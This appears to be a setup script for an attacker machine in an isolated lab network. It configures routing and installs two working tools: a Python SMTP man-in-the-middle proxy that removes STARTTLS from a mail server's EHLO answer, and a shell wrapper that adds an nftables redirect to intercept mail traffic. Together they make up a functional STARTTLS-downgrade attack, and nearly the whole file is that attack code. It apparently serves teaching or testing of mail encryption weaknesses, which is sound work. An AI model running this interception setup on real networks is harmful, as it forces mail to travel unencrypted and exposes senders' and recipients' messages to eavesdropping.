# attacker: owns pyite-lab.example (a look-alike domain, mail.pyite-lab.example = 198.51.100.10) and,
# since it took over the router in front of partner.lab, sits on the path to mx2 (eth2).
ip link set eth1 mtu 1500
ip link set eth2 mtu 1500
ip addr add 198.51.100.10/24 dev eth1
ip addr add 192.168.6.1/24 dev eth2
ip route add default via 198.51.100.1
# its own mail leaves from its public address, also towards mx2
ip route replace 192.168.6.0/24 dev eth2 src 198.51.100.10
sysctl -qw net.ipv4.ip_forward=1
printf 'nameserver 192.168.2.10\n' > /etc/resolv.conf
mkdir -p /root/attacks
cat > /root/attacks/strip-starttls.py <<'PY'
#!/usr/bin/env python3
"""strip-starttls (ours): a man in the middle for SMTP. nftables sends connections for mx2:25 here;
we open our own connection to mx2, pass every line through, and delete STARTTLS from mx2's EHLO answer,
so the sender believes mx2 can't encrypt. With --once, stop after the first connection."""
import socket, sys, threading
MX2 = ("192.168.6.10", 25)


def pump(src, dst, strip):
    buf = b""
    while True:
        data = src.recv(4096)
        if not data:
            break
        if not strip:
            dst.sendall(data)
            continue
        buf += data
        *lines, buf = buf.split(b"\r\n")
        out = []
        for line in lines:
            if line[4:].upper().startswith(b"STARTTLS"):
                print("stripped:", line.decode(), flush=True)
                continue
            out.append(line)
        dst.sendall(b"".join(l + b"\r\n" for l in out))
    try:
        dst.shutdown(socket.SHUT_WR)
    except OSError:
        pass


def handle(client):
    server = socket.create_connection(MX2, timeout=30)
    back = threading.Thread(target=pump, args=(server, client, True), daemon=True)
    back.start()
    pump(client, server, False)
    back.join(5)


srv = socket.socket()
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(("0.0.0.0", 10025))
srv.listen(8)
while True:
    c, peer = srv.accept()
    print("connection from", peer[0], flush=True)
    if "--once" in sys.argv:
        handle(c)
        break
    threading.Thread(target=handle, args=(c,), daemon=True).start()
PY
cat > /root/attacks/strip-on <<'SH'
#!/bin/sh
# strip-on [SECONDS] [--once]: intercept SMTP to mx2 for SECONDS (default 30), or until the first
# connection is over with --once; then remove the redirect, so everything is as before.
t=${1:-30}
once=$2
pkill -f strip-starttls.py 2>/dev/null
nft delete table ip strip 2>/dev/null
setsid sh -c "timeout $t python3 /root/attacks/strip-starttls.py $once >> /root/attacks/strip.log 2>&1; nft delete table ip strip 2>/dev/null" >/dev/null 2>&1 &
sleep 0.5
nft -f - <<'NFT'
table ip strip {
  chain pre {
    type nat hook prerouting priority dstnat;
    iifname "eth1" ip daddr 192.168.6.10 tcp dport 25 counter redirect to :10025
  }
}
NFT
echo "stripping STARTTLS from mx2's answers for ${t} s${once:+ (one connection)}; log: /root/attacks/strip.log"
SH
chmod 755 /root/attacks/strip-starttls.py /root/attacks/strip-on
